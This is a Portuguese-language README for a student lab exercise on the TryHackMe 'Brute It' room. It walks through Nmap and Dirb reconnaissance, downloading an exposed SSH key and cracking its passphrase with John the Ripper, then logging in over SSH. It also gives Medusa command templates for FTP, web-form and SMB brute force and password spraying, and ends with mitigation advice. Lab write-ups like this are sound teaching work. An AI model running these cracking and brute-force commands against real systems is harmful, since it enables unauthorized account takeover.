# Auditoria de Segurança: Ataques de Força Bruta com Medusa

Projeto prático de simulação de ataques de força bruta em ambientes controlados, utilizando Kali Linux e ferramentas de auditoria de segurança, com o objetivo de compreender vetores de ataque comuns (chave SSH exposta, formulário web, SMB) e propor medidas de mitigação.

## Índice

- [Objetivo](#objetivo)
- [Justificativa de adaptação de escopo](#justificativa-de-adaptação-de-escopo)
- [Ambiente utilizado](#ambiente-utilizado)
- [Metodologia](#metodologia)
- [1. Reconhecimento (Nmap)](#1-reconhecimento-nmap)
- [2. Enumeração de diretórios web (Dirb)](#2-enumeração-de-diretórios-web-dirb)
- [3. Vetor SSH: chave privada exposta → acesso completo](#3-vetor-ssh-chave-privada-exposta--acesso-completo)
- [4. Ataque de força bruta em FTP](#4-ataque-de-força-bruta-em-ftp)
- [5. Ataque automatizado em formulário web](#5-ataque-automatizado-em-formulário-web)
- [6. Password spraying em SMB](#6-password-spraying-em-smb)
- [7. Validação de acessos](#7-validação-de-acessos)
- [8. Wordlists utilizadas](#8-wordlists-utilizadas)
- [9. Recomendações de mitigação](#9-recomendações-de-mitigação)
- [10. Aprendizados e reflexões](#10-aprendizados-e-reflexões)

---

## Objetivo

Simular cenários de ataque de força bruta em serviços comuns (FTP, aplicação web e SMB), utilizando o Kali Linux e ferramentas como Medusa e John the Ripper, para:

- Compreender como ataques de força bruta e quebra de credenciais funcionam na prática em diferentes vetores;
- Exercitar o uso de ferramentas de auditoria de segurança em ambiente controlado e autorizado;
- Documentar todo o processo técnico de forma clara, do reconhecimento à validação de acesso;
- Propor medidas de mitigação para cada vulnerabilidade identificada.

## Justificativa de adaptação de escopo

O desafio original solicita três cenários específicos de força bruta — **FTP**, **formulário web (DVWA)** e **password spraying em SMB** — executados sobre duas VMs locais (Kali Linux e Metasploitable 2) via VirtualBox.

Este projeto **não cobre os três cenários na íntegra**, e isso é intencional e justificado a seguir, em vez de omitido:

- O notebook utilizado possui configuração de hardware insuficiente para rodar duas VMs completas simultaneamente (processador Intel Pentium Gold 7505, **4 GB de RAM**, armazenamento limitado) — rodar Kali Linux completo + Metasploitable 2 ao mesmo tempo no VirtualBox não era viável sem travamentos constantes.
- A alternativa de usar uma **VM na nuvem paga** (AWS, GCP, Azure) foi avaliada e descartada deliberadamente: o desafio é de caráter educacional, e o objetivo foi resolvê-lo com os recursos gratuitos disponíveis, sem incorrer em custo financeiro para cumprir uma atividade acadêmica.
- A solução adotada foi o uso da plataforma gratuita **TryHackMe**, que fornece Kali Linux (AttackBox) e máquinas vulneráveis já provisionadas via navegador, **sem custo e sem exigir hardware local**. Essa plataforma, no entanto, impõe duas limitações próprias que impactaram o escopo final:
  1. O plano gratuito limita o uso do AttackBox a **1 hora por dia**, o que fragmentou o trabalho em várias sessões curtas ao longo de dias diferentes;
  2. A sala gratuita utilizada ("Brute It") expõe apenas os serviços **SSH e HTTP** — não há FTP nem SMB disponíveis nela. Cobrir os três cenários exigiria múltiplas salas adicionais e, consequentemente, múltiplas janelas de 1h, o que não foi possível concluir dentro do prazo de entrega.

Diante dessas restrições, o escopo foi **adaptado para o que o próprio enunciado permite** ("você pode adaptar à sua realidade... ou apenas documentar em detalhes o que aprendeu"): em vez dos três cenários exatos, este projeto documenta uma **cadeia de ataque de força bruta completa e validada** sobre o vetor disponível no ambiente gratuito (chave SSH exposta → quebra de senha → acesso real ao sistema — seção 3), com os cenários de FTP e SMB mantidos no README como **pendências explícitas e documentadas**, incluindo os comandos exatos que seriam utilizados caso o ambiente estivesse disponível.

## Ambiente utilizado

> **Observação sobre adaptação do ambiente:** o desafio original propõe o uso de duas VMs locais (Kali Linux e Metasploitable 2) via VirtualBox, em rede host-only. Devido a limitações de hardware do notebook utilizado neste projeto (processador Intel Pentium Gold 7505, 4 GB de RAM), optou-se por uma adaptação **tecnicamente equivalente**: o ambiente de ataque (Kali Linux) e a máquina vulnerável foram executados na plataforma online **TryHackMe**, através do recurso **AttackBox** (Kali Linux pré-configurado, acessível via navegador) e de uma **Lab Machine** (máquina alvo vulnerável — sala "Brute It"), ambos provisionados na infraestrutura da plataforma.

Essa adaptação preserva integralmente a metodologia do desafio — mesmas ferramentas (Nmap, Dirb, Medusa, John the Ripper), mesma lógica de ataque de força bruta, e mesmo processo de documentação — mudando apenas onde as VMs são hospedadas.

> **Nota sobre o IP do alvo:** por se tratar de um ambiente efêmero (o AttackBox gratuito tem limite de 1h/dia), a Lab Machine foi reiniciada entre sessões, o que gerou IPs diferentes ao longo do projeto (`10.67.184.89` na primeira sessão e `10.65.153.197` na sessão final). Os serviços e vulnerabilidades identificados permaneceram os mesmos em ambas as sessões, já que se trata da mesma máquina/sala.

| Componente | Descrição |
|---|---|
| Máquina de ataque | Kali Linux (TryHackMe AttackBox) |
| Máquina alvo | Lab Machine — sala "Brute It" (TryHackMe) |
| Rede | Rede interna provisionada pela plataforma TryHackMe |
| Ferramentas | Nmap, Dirb, Medusa, John the Ripper, ssh2john, OpenSSL, curl |

## Metodologia

O processo seguiu as etapas clássicas de um teste de intrusão controlado:

1. **Reconhecimento** — identificação de serviços e portas abertas no alvo;
2. **Enumeração** — levantamento de informações adicionais (diretórios web, arquivos expostos);
3. **Exploração** — execução dos ataques de força bruta e quebra de credenciais;
4. **Validação** — confirmação de que as credenciais obtidas realmente concedem acesso ao sistema;
5. **Documentação e mitigação** — registro do processo e proposição de contramedidas.

---

## 1. Reconhecimento (Nmap)

Primeiro passo: identificar quais portas e serviços estavam expostos na máquina alvo.

```bash
nmap -sV 10.67.184.89
```

**Resultado obtido:**

```
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-12-17 15:36 UTC
Nmap scan report for ip-10-67-184-89.ec2.internal (10.67.184.89)
Host is up (0.00066s latency).
Not shown: 998 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Apache httpd 2.4.29 ((Ubuntu))
MAC Address: 12:FF:E8:1D:DC:B3 (Unknown)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 7.54 seconds
```

**Análise:** apenas duas portas abertas — SSH (22) e HTTP (80). Não havia FTP nem SMB expostos nesta máquina específica, o que direcionou a investigação inicial para o vetor web/SSH, com os cenários de FTP e SMB sendo cobertos em salas complementares (ver seções 4 e 6).

![Resultado do Nmap](images/01-nmap-scan.png)

---

## 2. Enumeração de diretórios web (Dirb)

Ao acessar a porta 80 via navegador, encontrou-se apenas a página padrão do Apache2 Ubuntu ("It works!"), sem formulário de login visível. Para investigar diretórios ocultos, foi utilizado o Dirb:

```bash
dirb http://10.65.153.197
```

**Resultado obtido (resumido):**

```
WORDLIST_FILES: /usr/share/dirb/wordlists/common.txt
GENERATED WORDS: 4612

---- Scanning URL: http://10.65.153.197/ ----
==> DIRECTORY: http://10.65.153.197/admin/
+ http://10.65.153.197/index.html (CODE:200|SIZE:10918)
+ http://10.65.153.197/server-status (CODE:403|SIZE:278)

---- Entering directory: http://10.65.153.197/admin/ ----
+ http://10.65.153.197/admin/index.php (CODE:200|SIZE:671)
==> DIRECTORY: http://10.65.153.197/admin/panel/

---- Entering directory: http://10.65.153.197/admin/panel/ ----
+ http://10.65.153.197/admin/panel/id_rsa (CODE:200|SIZE:1766)
+ http://10.65.153.197/admin/panel/index.php (CODE:302|SIZE:379)

DOWNLOADED: 13836 - FOUND: 5
```

**Análise:** foram encontrados dois pontos de interesse dentro de `/admin/panel/`:
- `index.php` — redireciona (HTTP 302) para uma área de login (`Location: admin`), candidato ao ataque de força bruta em formulário web;
- `id_rsa` — um arquivo de **chave privada SSH exposto publicamente** via HTTP, sem qualquer controle de acesso — uma falha grave de configuração.

![Resultado do Dirb](images/02-dirb-scan.png)

---

## 3. Vetor SSH: chave privada exposta → acesso completo

Esta seção documenta uma cadeia de ataque completa, do achado inicial até o acesso real ao sistema — um vetor não previsto no escopo original do desafio (FTP/Web/SMB), mas identificado organicamente durante a enumeração, e documentado por demonstrar de forma muito clara o conceito central do desafio: **uma credencial fraca ou exposta compromete todo um sistema**.

### 3.1 Download da chave exposta

```bash
curl -v http://10.65.153.197/admin/panel/id_rsa -o id_rsa
```

A chave foi obtida com sucesso (HTTP 200) e está protegida por senha (`Proc-Type: 4,ENCRYPTED`):

![Chave SSH encontrada](images/03-id-rsa-found.png)

Além disso, ao investigar a página de login (`/admin/panel/index.php`), a resposta HTTP revelou uma pista direta sobre o usuário-alvo:

```
HTTP/1.1 302 Found
Set-Cookie: PHPSESSID=9l9557j283rc30i10darqr1r26; path=/
Location: admin

<h1>Hello john, finish the development of the site, here's your
<a href="id_rsa">RSA private key.</a></h1>
```

Essa mensagem confirmou que a chave pertence ao usuário **`john`** — informação essencial para a etapa de validação de acesso (seção 3.3).

### 3.2 Quebra da senha da chave (John the Ripper)

```bash
chmod 600 id_rsa
ssh2john id_rsa > id_rsa_hash
john --wordlist=/usr/share/wordlists/rockyou.txt id_rsa_hash
```

**Senha quebrada com sucesso:**

```
Loaded 1 password hash (SSH, SSH private key [MD5/bcrypt-pbkdf/[3]DES/AES 32/64])
rockinroll       (id_rsa)
```

![Quebra de senha da chave SSH](images/04-john-ssh-crack.png)

### 3.3 Acesso SSH validado

```bash
ssh -i id_rsa john@10.65.153.197
```

Ao informar a passphrase `rockinroll`, o acesso foi concedido com sucesso:

```
Welcome to Ubuntu 18.04.4 LTS (GNU/Linux 4.15.0-118-generic x86_64)
...
Last login: Wed Sep 30 14:06:18 2020 from 192.168.1.106
john@bruteit:~$
```

![Acesso SSH validado com sucesso](images/05-ssh-access-success.png)

### 3.4 Evidência de acesso (pós-exploração)

```bash
whoami && hostname && ls -la
```

```
john
bruteit
total 40
drwxr-xr-x 5 john john 4096 Sep 30  2020 .
...
-rw-r--r-- 1 root root   33 Aug 16  2020 user.txt
```

![Evidência whoami/hostname/ls](images/06-ssh-whoami-evidence.png)

Por fim, o conteúdo do arquivo `user.txt` confirma a conclusão bem-sucedida do vetor de ataque:

```bash
cat user.txt
```
```
THM{a_password_is_not_a_barrier}
```

![Flag capturada](images/07-flag-captured.png)

### 3.5 Resumo da cadeia de ataque

```
Enumeração web (Dirb)
   └─> Chave SSH privada exposta publicamente (/admin/panel/id_rsa)
         └─> Quebra de senha da chave via John the Ripper + rockyou.txt
               └─> Senha obtida: "rockinroll"
                     └─> Autenticação SSH bem-sucedida (usuário "john")
                           └─> Acesso total ao sistema confirmado
```

**Observação técnica adicional:** durante os testes, tentativas de login SSH com usuários incorretos (`root`, `ubuntu`, `frank`) resultaram em `Connection closed by <IP> port 22` logo após a tentativa — um comportamento consistente com mecanismos de limitação de tentativas (ex.: `fail2ban` ou configuração de `MaxAuthTries`/bloqueio temporário do SSH). Isso foi validado isolando a causa com `openssl rsa -in id_rsa -check -noout`, que confirmou a passphrase correta independentemente da rede, indicando que o bloqueio era do lado do servidor, não da credencial.

---

## 4. Ataque de força bruta em FTP

> **Status: pendente.** A máquina da sala "Brute It" não expõe o serviço FTP (ver resultado do Nmap na seção 1). Este cenário requer uma sala complementar do TryHackMe com o serviço FTP disponível, mantendo a mesma metodologia.

Comando de referência a ser executado:

```bash
medusa -h <IP_ALVO> -U wordlists/usuarios.txt -P wordlists/senhas.txt -M ftp
```

**Pontos a documentar quando concluído:**
- [ ] Print do comando em execução
- [ ] Print do resultado (`ACCOUNT FOUND`)
- [ ] Print de validação do acesso FTP com a credencial encontrada

![Ataque de força bruta FTP](images/08-ftp-medusa-attack.png)
![Resultado do ataque FTP](images/09-ftp-success.png)

---

## 5. Ataque automatizado em formulário web

A página `/admin/panel/index.php` redireciona para uma tela de login (seção 3.1). Embora o acesso ao sistema já tenha sido validado via SSH (seção 3), o desafio pede especificamente a automação de tentativas no **formulário** de login — etapa ainda não executada com o Medusa.

Comando de referência a ser executado (ajustar nomes de campos conforme inspeção da página de login renderizada):

```bash
medusa -h 10.65.153.197 -u john -P wordlists/senhas.txt -M web-form \
  -m FORM:"/admin/panel/index.php:username=^USER^&password=^PASS^&Login=Login:F=incorrect"
```

> **Status: pendente.** Falta renderizar a página de login (`/admin/panel/index.php` redireciona para `admin` — é necessário seguir o redirecionamento no navegador) para identificar os nomes exatos dos campos do formulário e a mensagem de erro de login inválido (necessária para o parâmetro `F=` do Medusa).

**Pontos a documentar quando concluído:**
- [ ] Print da tela de login renderizada
- [ ] Print do comando Medusa em execução
- [ ] Print do resultado (credencial válida encontrada)

![Tela de login do formulário web](images/10-web-login-page.png)
![Ataque de força bruta no formulário web](images/11-web-medusa-attack.png)
![Resultado do ataque web](images/12-web-success.png)

---

## 6. Password spraying em SMB

> **Status: pendente.** A máquina atual não expõe SMB. Este cenário será realizado em uma sala complementar do TryHackMe com o serviço SMB disponível.

Comandos de referência a serem executados:

```bash
# Enumeração de usuários
enum4linux -a <IP_ALVO>
# ou
smbclient -L //<IP_ALVO>/ -N

# Password spraying
medusa -h <IP_ALVO> -U usuarios_smb.txt -p "<senha_testada>" -M smbnt
```

**Pontos a documentar quando concluído:**
- [ ] Print da enumeração de usuários via SMB
- [ ] Print do comando de password spraying em execução
- [ ] Print do resultado (usuário/senha válidos)

![Enumeração SMB](images/13-smb-enum.png)
![Password spraying SMB](images/14-smb-medusa-spray.png)
![Resultado do ataque SMB](images/15-smb-success.png)

---

## 7. Validação de acessos

| Vetor | Credencial encontrada | Acesso validado | Evidência |
|---|---|---|---|
| **SSH (chave exposta)** | usuário `john` / passphrase `rockinroll` | ✅ **Validado** | `images/05-ssh-access-success.png`, `images/06-ssh-whoami-evidence.png`, `images/07-flag-captured.png` |
| FTP | *(pendente — serviço não disponível nesta sala)* | ⏳ | `images/09-ftp-success.png` |
| Web (formulário) | *(pendente)* | ⏳ | `images/12-web-success.png` |
| SMB | *(pendente — serviço não disponível nesta sala)* | ⏳ | `images/15-smb-success.png` |

---

## 8. Wordlists utilizadas

Para fins didáticos, foram criadas wordlists simples e pequenas (em vez de listas massivas como `rockyou.txt`), disponíveis em [`/wordlists`](./wordlists):

- [`usuarios.txt`](./wordlists/usuarios.txt) — nomes de usuário comuns testados nos formulários e serviços
- [`senhas.txt`](./wordlists/senhas.txt) — senhas fracas/comuns testadas nos ataques de força bruta

Para a quebra de senha da chave SSH (seção 3.2), foi utilizada a wordlist `rockyou.txt`, nativa do Kali Linux, por se tratar de um alvo de hash criptográfico que exige uma base maior de tentativas — a senha `rockinroll`, embora não trivial, consta nessa lista amplamente conhecida de senhas vazadas.

---

## 9. Recomendações de mitigação

Com base nas vulnerabilidades identificadas, seguem as recomendações:

- **Exposição de arquivos sensíveis:** chaves privadas, credenciais e arquivos de configuração nunca devem ficar acessíveis via HTTP. O achado da seção 3 — uma chave SSH disponível publicamente em `/admin/panel/id_rsa` — é um exemplo direto de como uma falha simples de configuração do servidor web pode levar ao comprometimento total de uma conta de sistema. Restringir permissões de diretório e revisar regularmente o conteúdo publicamente acessível do servidor web.
- **Políticas de senha/passphrase forte:** mesmo com uma chave privada bem protegida criptograficamente, uma passphrase fraca (presente em wordlists públicas como `rockyou.txt`) anula essa proteção, como demonstrado na quebra em segundos pelo John the Ripper.
- **Bloqueio de tentativas (rate limiting / lockout):** o próprio ambiente testado demonstrou esse mecanismo em ação — tentativas de SSH com usuários incorretos resultaram em fechamento de conexão, sugerindo proteção ativa contra força bruta. Esse tipo de controle (`fail2ban`, `MaxAuthTries`) deve ser aplicado a todos os serviços de autenticação, incluindo formulários web.
- **Autenticação multifator (MFA):** adicionar uma camada extra de autenticação, especialmente em serviços administrativos (SSH, painéis de login).
- **Desabilitar protocolos obsoletos:** versões antigas de SMB (SMBv1) devem ser desabilitadas, pois são alvo fácil de enumeração e ataques conhecidos.
- **Segmentação de rede:** serviços sensíveis (FTP, SMB) não deveriam estar expostos diretamente à rede externa sem necessidade — uso de VPN ou redes internas restritas reduz a superfície de ataque.
- **Monitoramento e alertas:** logs de autenticação devem ser monitorados para identificar padrões de força bruta (múltiplas tentativas falhas em curto intervalo de tempo).

---

## 10. Aprendizados e reflexões

Este projeto evidenciou, na prática, um dos princípios centrais da segurança da informação: **uma única credencial fraca ou mal protegida pode comprometer todo um sistema**, independente de quão robusta seja a infraestrutura ao redor. A cadeia de ataque documentada na seção 3 — partindo de um simples arquivo exposto por engano em um servidor web até acesso administrativo completo via SSH — ilustra isso de forma direta.

Também foi um aprendizado prático lidar com restrições reais de ambiente: a limitação de hardware do notebook utilizado, somada à decisão consciente de não recorrer a serviços de nuvem pagos para uma atividade acadêmica, exigiu adaptar toda a infraestrutura original do desafio (VirtualBox local) para uma plataforma online gratuita (TryHackMe) — sem perder a validade técnica do exercício, mas aceitando as limitações de tempo (1h/dia de AttackBox) e de escopo (serviços disponíveis na sala gratuita) que essa escolha impôs. Isso reforçou que, em segurança da informação assim como em TI de forma geral, saber adaptar ferramentas e metodologias às condições reais disponíveis — e documentar essas decisões com transparência — é tão parte do trabalho quanto a execução técnica em si.

Por fim, o processo de documentação passo a passo — incluindo os próprios erros de digitação e tentativas fracassadas registrados ao longo do caminho — mostrou como a persistência e a investigação sistemática (como isolar se o problema estava na chave, na rede ou no servidor) são tão parte do processo de pentest quanto o sucesso final do ataque.

---

## Estrutura do repositório

```
.
├── README.md
├── wordlists/
│   ├── usuarios.txt
│   └── senhas.txt
└── images/
    ├── 01-nmap-scan.png
    ├── 02-dirb-scan.png
    ├── 03-id-rsa-found.png
    ├── 04-john-ssh-crack.png
    ├── 05-ssh-access-success.png
    ├── 06-ssh-whoami-evidence.png
    ├── 07-flag-captured.png
    ├── 08-ftp-medusa-attack.png
    ├── 09-ftp-success.png
    ├── 10-web-login-page.png
    ├── 11-web-medusa-attack.png
    ├── 12-web-success.png
    ├── 13-smb-enum.png
    ├── 14-smb-medusa-spray.png
    └── 15-smb-success.png
```

---

## Aviso legal

Este projeto foi realizado exclusivamente em ambiente controlado e autorizado (laboratórios da plataforma TryHackMe), com fins educacionais. As técnicas aqui documentadas não devem ser aplicadas contra sistemas sem autorização explícita do proprietário.
